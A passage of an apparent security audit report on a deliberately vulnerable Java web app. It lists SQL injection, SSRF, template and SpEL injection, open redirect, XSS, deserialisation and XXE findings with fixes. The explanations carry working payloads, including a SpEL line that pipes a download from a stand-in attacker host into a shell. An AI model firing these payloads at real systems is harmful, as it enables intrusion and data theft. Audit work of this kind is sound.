- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the user input is embedded into the SQL text before preparation, so the parameter binding protection is completely bypassed. `GET /sqli/jdbc/ps/vuln?username=joychou' or 'a'='a` returns all users with their password values, enabling full table disclosure and further exploitation (UNION-based extraction of other tables/columns, boolean/time-based blind injection).

### [HIGH] MyBatis SQL injection through `${}` interpolation (`findByUserNameVuln01`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` request parameter is passed to a MyBatis mapper method that (per the endpoint documentation, `select * from users where username = 'joychou' or '1'='1'`) uses `${}` string substitution instead of `#{}` parameter binding. Because the value is injected as raw SQL text, `GET /sqli/mybatis/vuln01?username=joychou' or '1'='1` returns every user record including password hashes, and UNION/boolean/time-based payloads allow full database compromise.

### [HIGH] MyBatis SQL injection through `${}` interpolation in `LIKE` clause (`findByUserNameVuln02`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The mapper method builds a `LIKE '%<value>%'` query with `${}` interpolation, so the attacker-controlled `username` breaks out of the string literal: `GET /sqli/mybatis/vuln02?username=joychou' or '1'='1` yields all rows. The `like` wildcard/quote context also allows UNION-based extraction and blind injection to read arbitrary data from the database.

### [HIGH] SQL injection in `ORDER BY` clause via MyBatis `${}` (`findByUserNameVuln03`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated directly into the `ORDER BY` clause (`select * from users order by id desc-- asc`). An attacker can inject `sort=id desc--` to strip the trailing clause, or use `IF()`/`SLEEP()` conditional expressions for boolean/time-based blind extraction of data from any table (e.g. `sort=(select sleep(5))`), or `union select` to exfiltrate additional columns.

### [MEDIUM] Sensitive data exposure: user password hashes returned in HTTP responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The query results, including the `password` column, are appended to the response body and returned to the client. Combined with the injection flaws above, this endpoint hands an anonymous attacker the full credential table of the application, enabling offline cracking of password hashes and account takeover of every user.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery via unvalidated URL fetch (URLConnection)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` request parameter is passed unvalidated to `HttpUtils.URLConnection`, which opens a connection to the attacker-supplied URL. Any anonymous client can request `/ssrf/urlConnection/vuln?url=file:///etc/passwd` (the Javadoc in the file documents exactly this) or `url=http://127.0.0.1:8080/...` to reach internal-only services (cloud metadata endpoints, admin panels, databases). The response body is returned to the caller, turning the server into an open proxy and leaking internal network content.

### [CRITICAL] SSRF in HttpURLConnection endpoint (no protocol/host validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Identical issue to the previous endpoint but through `HttpURLConnection`: no scheme allow-list, no host/IP validation, no redirect protection. An attacker can use `http://`, `file://`, `jar:`, `netdoc:` etc. to read local files or probe internal hosts, with the fetched content reflected in the HTTP response.

### [CRITICAL] SSRF + local file disclosure via `URL.openStream()` in openStream endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        ...
            URL u = new URL(url);
            ...
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }
```
- **Explanation**: `new URL(url).openStream()` supports the `file:` protocol (and `http:`/`https:` for internal hosts). The stream is streamed back verbatim to the client, so `/ssrf/openStream?url=file:///etc/passwd` discloses arbitrary local files readable by the service account, and `url=http://169.254.169.254/latest/meta-data/` (or any internal service) performs SSRF with full response exfiltration.

### [HIGH] HTTP response header injection (CRLF) via attacker-controlled filename
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123`
- **CWE**: CWE-113
- **Evidence**:
```java
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The download filename is derived directly from the user-supplied `url` parameter and concatenated into a response header without sanitization or quoting. A URL containing CR/LF sequences (e.g. `url=http://x/a%0d%0aSet-Cookie:%20a=b`) lets an attacker inject additional HTTP headers (or split the response), enabling cookie/session fixation or response splitting attacks against clients and any intermediate proxy.

### [HIGH] SSRF in Apache HttpAsyncClient endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The `url` parameter is forwarded to the async HTTP client with no scheme/host/IP validation and no SSRF hook installed. An attacker can request internal endpoints (e.g. `http://127.0.0.1:8080/actuator/env`, `http://10.x.x.x/`) and read the responses, exposing internal services and secrets.

### [HIGH] SSRF in RestTemplate endpoints (redirects enabled/disabled, no URL validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }


    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: Both endpoints pass the raw `url` parameter to the service layer, which performs the HTTP request and returns the body. No allow-list, DNS/IP validation, or SSRF hook is applied. `vuln2` additionally follows redirects, so an attacker can bypass a naive initial-URL check by redirecting to an internal address. Impact: internal network scanning, access to metadata services, and data exfiltration through the response.

### [HIGH] SSRF in Hutool HttpUtil endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: `HttpUtil.get(url)` performs a GET to the attacker-controlled URL with no validation, returning the response body to the client. This provides a generic open HTTP proxy to internal hosts, cloud metadata endpoints, and any service reachable from the app server.

### [MEDIUM] DNS rebinding / TOCTOU bypass in dnsrebind endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-367
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL is validated once (`checkSSRFWithoutRedirect`) and then resolved again by `HttpUtil.get(url)`. The attacker controls DNS for their domain and can serve a public IP during the validation lookup and a private/loopback IP (e.g. `127.0.0.1`) for the subsequent request (DNS rebinding), bypassing the check and achieving SSRF against internal services. Additionally, `Security.setProperty("networkaddress.cache.negative.ttl", "0")` mutates a global JVM-wide security setting, degrading DNS caching behaviour for the entire application (denial-of-service / resolver pressure) and persisting for the process lifetime.

### [MEDIUM] Global JVM-wide SSRF protection hook is disabled by any concurrent request
- **File**: `src/main/java/org/joychou/controller/SSRF.java:58`
- **CWE**: CWE-362
- **Evidence**:
```java
        try {
            SecurityUtil.startSSRFHook();
            return HttpUtils.URLConnection(url);
        } catch (SSRFException | IOException e) {
            return e.getMessage();
        } finally {
            SecurityUtil.stopSSRFHook();
        }
```
- **Explanation**: The "secured" endpoints (`/urlConnection/sec`, `/HttpURLConnection/sec`, `/request/sec`, `/ImageIO/sec`, `/okhttp/sec`, `/httpclient/sec`, `/commonsHttpClient/sec`, `/Jsoup/sec`, `/IOUtils/sec`) rely on a process-wide hook (`startSSRFHook`/`stopSSRFHook`) rather than per-request validation. Because the hook state is global, a concurrent request that completes (or an exception path) and calls `stopSSRFHook()` removes the protection while another thread is still performing its fetch, allowing an attacker to time a request to a protected endpoint so that it runs unprotected and reaches internal hosts. The same pattern also means a failed request can silently disable protection for all in-flight requests.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) via Apache Velocity `evaluate()` with user-controlled template
- **File**: `src/main/java/org/oychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is bound directly from the HTTP query string and passed unmodified into `Velocity.evaluate()`, which compiles and executes it as a Velocity template. No sanitization, escaping, or allow-listing of directives is performed.

An attacker can issue a request such as:

```
GET /ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22id%22)
```

Velocity's default `SecureIntrospector` still permits reflection on public methods of public classes, so `$e.getClass().forName(...)` chains allow reaching `java.lang.Runtime.getRuntime().exec(...)`. This yields arbitrary command execution on the server (the code's own comment demonstrates launching a calculator on macOS). The same primitive can be used to read/write arbitrary files, exfiltrate environment variables and secrets, or pivot internally.

Because the endpoint is exposed as an unauthenticated `GET` mapping under a predictable path, any remote client can achieve full remote code execution. The fix is to never pass user input to `Velocity.evaluate()`; instead render fixed, server-side templates and pass user data only as context values (or use a sandboxed `Uberspector`/`SecureIntrospector` with a restricted class list and disabled introspection).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Remote Code Execution via SpEL Injection (unrestricted expression evaluation)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:24-28`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The HTTP request parameter `value` is passed directly into `SpelExpressionParser.parseExpression()` and evaluated with the default `StandardEvaluationContext`, which permits arbitrary type references, constructor calls, static method calls and reflection. An unauthenticated attacker can simply request:

  `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec('curl http://attacker/x|sh')`

  The expression is evaluated server-side, so the command executes with the privileges of the application process (full RCE, file read/write, credential theft, lateral movement). The same applies to any SpEL payload such as `#{T(java.lang.Runtime)...}` or `new java.io.FileInputStream('/etc/passwd')`. The endpoint performs no authentication, authorization or input validation.

### [CRITICAL] Remote Code Execution via SpEL Template Injection (StandardEvaluationContext)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:35-42`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: The user-controlled `value` parameter is parsed as a SpEL template and evaluated against a fully permissive `StandardEvaluationContext`. The attacker only needs to wrap the payload in the template delimiters `#{...}`:

  `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('id')}`

  Because `StandardEvaluationContext` allows type references, method invocation and bean resolution, this yields arbitrary command execution on the server. The result is also returned in the HTTP response, allowing data exfiltration (e.g. reading `/etc/passwd` or environment variables containing secrets). This is a direct, unauthenticated RCE.

  Note: the "fixed" variant `spel_sec` (lines 47-54) correctly uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which blocks type references and arbitrary method calls — that mitigation is absent from the two vulnerable endpoints above.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect in `/urlRedirect/redirect` via unvalidated `url` parameter
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly into a `redirect:` view name with no whitelist check (unlike the `sendRedirect/sec` handler which calls `SecurityUtil.checkURL`). An attacker can craft a link such as `http://host/urlRedirect/redirect?url=https://evil.com/phish` and the server responds with `302 Location: https://evil.com/phish`. This enables phishing and credential theft on a trusted domain, and can be used to bypass redirect-URL filters in mail clients or reputation scanners.

### [HIGH] Open redirect in `/urlRedirect/setHeader` via raw `Location` header injection
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:43`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is written straight into the `Location` response header without any validation. A request to `http://host/urlRedirect/setHeader?url=https://evil.com` returns a permanent (301) redirect to the attacker-controlled host. 301 redirects are cached aggressively by browsers, so the phishing redirect persists even after the victim stops clicking. Depending on the servlet container's header handling, CRLF characters in `url` may also allow HTTP response splitting (header injection).

### [HIGH] Open redirect in `/urlRedirect/sendRedirect` via `response.sendRedirect()`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:55`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `HttpServletResponse.sendRedirect()` performs no validation of the target. `http://host/urlRedirect/sendRedirect?url=https://evil.com/login` produces a 302 redirect to an arbitrary external site, enabling phishing attacks that abuse the application's trusted domain. The secure variant exists at `/sendRedirect/sec`, but this endpoint remains publicly reachable and unprotected.

### [MEDIUM] Unvalidated internal forward to attacker-controlled path (access-control bypass / path traversal)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:67`
- **CWE**: CWE-22
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The `url` parameter is passed unsanitized to `getRequestDispatcher()`. The value is not restricted to a fixed path, so an attacker can forward to any internal path, e.g. `http://host/urlRedirect/forward?url=/admin/secret` or `?url=/WEB-INF/classes/application.properties` (readable on some containers/boot fat jars), or use `..` segments to escape the intended directory. Forwarded requests are dispatched to internal resources (including static resources and other controllers) and can bypass IP-based or URL-pattern access controls that only guard the original request path, exposing internal endpoints or configuration files. Additionally, the exception is only printed to stdout, leaking stack traces.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is taken verbatim from the query string and echoed back in the response body with no output encoding, no validation and no allow-listing. A request such as `GET /xss/reflect?xss=<script>alert(document.cookie)</script>` reflects attacker-controlled markup into the response. The controller declares no `produces` attribute and performs no content negotiation hardening, so the response is served under a content type derived from the request (and any front-end/proxy that maps this path to `text/html`, or any consumer that embeds the response body into a page, will execute the injected script in the victim's origin). The code is explicitly marked "Vuln Code" in the Javadoc, confirming the intent. Impact: session/cookie theft, CSRF-token exfiltration, arbitrary actions on behalf of the victim.

### [MEDIUM] Stored XSS by persisting unescaped payload in a cookie and re-emitting it
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: `store` writes the attacker-supplied `xss` parameter straight into the `xss` cookie with no sanitization, and `show` reads that cookie back and returns it unescaped. The payload therefore persists across requests and browsers (and is sent to the server on every subsequent request to the host), turning a one-shot injection into a persistent one: `GET /xss/stored/store?xss=<script>alert(1)</script>` followed by `GET /xss/stored/show` returns the stored script. Any component that renders the cookie value or the `/stored/show` output as HTML executes the script in the context of the application origin. The cookie is also attacker-settable, so a cookie-injection vector from a sibling host can plant the payload.

### [MEDIUM] Cookie created without HttpOnly / Secure flags
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The cookie is instantiated with the legacy two-argument constructor, so `HttpOnly` and `Secure` are both false. The value is therefore readable by JavaScript (`document.cookie`) and is transmitted over plain HTTP, allowing interception on the wire. Combined with the reflected/stored XSS above, an attacker who achieves script execution can read and exfiltrate this cookie, and a network attacker can read or inject it. Use `new Cookie("xss", value)` with `cookie.setHttpOnly(true); cookie.setSecure(true);` (and validate the value, since the servlet API rejects raw special characters).

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization with unrestricted type permissions (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:27-29`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint takes the raw HTTP request body (`WebUtils.getRequestBody(request)`) and feeds it straight into `XStream.fromXML()` after granting `AnyTypePermission.ANY`. This completely disables XStream's security framework, so any type on the classpath may be instantiated during deserialization. An attacker POSTing to `/xstream` with a crafted payload (e.g. a `java.lang.ProcessBuilder`/`Runtime.exec` chain, `javax.script.ScriptEngineManager`, or a dynamic-proxy/`java.beans.EventHandler` chain) achieves arbitrary code execution as the application user. The in-code comment claiming "update xstream to 1.4.11" is not a mitigation: `AnyTypePermission.ANY` re-opens the attack surface on every version, and XStream has had further deserialization CVEs after 1.4.11 (1.4.12–1.4.18 series). The endpoint is also unauthenticated/unrestricted, so it is directly reachable. Fix: use `xstream.allowTypesByWildcard(...)`/`allowTypes(...)` with an explicit allow-list, keep the default restrictive permission set, and upgrade to a current XStream release; better yet, do not deserialize untrusted XML at all.

### [HIGH] XML External Entity (XXE) injection via DomDriver
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:27`
- **CWE**: CWE-611
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
```
- **Explanation**: `DomDriver` parses the payload with a default `DocumentBuilderFactory` that does not disable DTDs or external entity resolution. A payload such as:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```
will cause the parser to resolve the external entity, allowing local file disclosure and SSRF to internal hosts (the parser will also attempt to fetch remote DTDs). Combined with the permissive type permissions, the same parser weakness broadens the attack surface. Mitigation: use `XppDriver`/StaxDriver with external entities disabled, or explicitly configure the `DocumentBuilderFactory` with `disallow-doctype-decl`, `external-general-entities=false`, `external-parameter-entities=false`, and `setExpandEntityReferences(false)`.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection via unconfigured `XMLReader`
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The request body is parsed by a default `XMLReader` with no hardening features (no `disallow-doctype-decl`, no disabling of external general/parameter entities). An attacker POSTing a payload such as:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>
```
to `/xxe/xmlReader/vuln` causes the parser to resolve the external entity. This yields local file disclosure (and, if the entity is used in a parameter/URL context, SSRF to internal hosts), plus denial of service via entity expansion ("billion laughs"). The same body is also written to the application log via `logger.info(body)`.

### [HIGH] XXE in JDOM2 `SAXBuilder` (no entity restrictions)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated with default settings, so DOCTYPE declarations and external entities are permitted. A POST to `/xxe/SAXBuilder/vuln` containing an external entity referencing `file:///etc/passwd` or an internal URL will be resolved by the parser, allowing arbitrary local file read and SSRF from the server, and enabling entity-expansion DoS.

### [HIGH] XXE in dom4j `SAXReader`
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `SAXReader` is created without any feature hardening, so external entities are resolved. POSTing a DOCTYPE with an external entity to `/xxe/SAXReader/vuln` results in the server reading local files (e.g. `/etc/passwd`, configuration files containing credentials) or issuing outbound requests to attacker-controlled hosts (SSRF). It also enables billion-laughs DoS.

### [HIGH] XXE in `SAXParser` (default factory configuration)
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` returns a factory with external entity resolution enabled by default. A crafted XML body sent to `/xxe/SAXParser/vuln` with an external entity will be resolved, allowing local file disclosure, SSRF, and entity-expansion DoS.

### [HIGH] XXE in Apache Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The `Digester` is used with default settings (no `disallow-doctype-decl`, no entity restrictions). A POST to `/xxe/Digester/vuln` containing an external entity declaration causes the parser to fetch local files or internal URLs, resulting in file disclosure/SSRF and possible DoS.

### [HIGH] XXE in `DocumentBuilder` parsing the raw request stream
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The default `DocumentBuilderFactory` resolves external entities. Because the parsed node values are echoed back in the HTTP response (`buf.append(... node.getTextContent())`), this endpoint is a fully reflective XXE: an attacker POSTs `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` to `/xxe/DocumentBuilder/vuln` and receives the file contents in the response body. Internal URLs can be targeted for SSRF.

### [HIGH] XInclude-based file disclosure in `DocumentBuilder` (XInclude enabled, no entity hardening)
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude processing is explicitly enabled and no DOCTYPE/entity restrictions are applied. An attacker POSTs to `/xxe/DocumentBuilder/xinclude/vuln`:
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>
```
The included file content is pulled into the document and logged/reflected, giving arbitrary local file read and SSRF without needing entity declarations.

### [MEDIUM] XInclude remains enabled in the "fixed" endpoint, allowing file inclusion
- **File**: `src/main/java/org/joychou/controller/XXE.java:317`
- **CWE**: CWE-611
- **Evidence**:
```java
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```
- **Explanation**: The hardening only disables DOCTYPE/external entities; `setXIncludeAware(true)` is still active, so `xi:include` directives are still processed. A request to `/xxe/DocumentBuilder/xinclude/sec` with an `xi:include href="file:///etc/passwd"` still reads local files (and can reach internal HTTP endpoints for SSRF), so the endpoint is not actually remediated. XInclude must be disabled (`setXIncludeAware(false)`) or the included resource restricted.

### [HIGH] XXE in `XMLReader` obtained from a default `SAXParser`
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` inherits the default (unsafe) parser configuration, so external entities are resolved. POSTing an entity-bearing XML document to `/xxe/XMLReader/vuln` results in local file disclosure / SSRF / entity-expansion DoS.

### [HIGH] XXE via XMLBeam `ProjectedPayload` deserialization (CVE-2018-1259 pattern)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The `@ProjectedPayload` interface is bound from the request body, and Spring Data Commons' XMLBeam support parses `application/xml` payloads with a SAX-based reader. In vulnerable Spring Data Commons versions (fixed in 2.0.5 / 2.1.6) the underlying parser resolves external entities, so sending `Content-Type: application/xml` with a DOCTYPE/external entity to `/xxe/xmlbeam/vuln` triggers XXE (file disclosure/SSRF), and the extracted value is even echoed back in the response ("hello, %s!"). The `@XBRead("//userName")` XPath is also evaluated against attacker-controlled XML, so injected nodes are reflected in the response.

### [MEDIUM] XXE in dom4j `DocumentHelper.parseText` (library-version dependent)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses dom4j's default `SAXReader`, which resolves external entities in dom4j < 2.1.1. The in-code comment acknowledges that only dom4j 2.1.1+ disables entity processing, so this endpoint is exploitable whenever the resolved dom4j dependency is older. A POST to `/xxe/DocumentHelper/vuln` with an external entity yields local file read / SSRF. The dependency version should be pinned to >= 2.1.1 (and ideally the parser hardened explicitly).

### [LOW] Internal exception details returned to the client
- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: Raw exception messages (which can include file paths, parser state, and library versions) are echoed to the caller, aiding reconnaissance. The stack trace is also printed to stdout, which in containerized deployments may be exposed. Return a generic error message instead.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection when parsing untrusted OOXML uploads
- **File**: `src/main/java/org/oychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an arbitrary user-supplied `.xlsx` file and hands its raw bytes to `XSSFWorkbook`, which internally parses the OOXML package with an XML parser that, in the affected Apache POI versions (≤ 3.10 per the code's own note; the fix is POI ≥ 3.15), resolves external entities and processes DTDs. An attacker uploads a crafted spreadsheet whose `xl/worksheets/sheet1.xml` (or other package part) contains a DOCTYPE with an external entity, e.g.:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
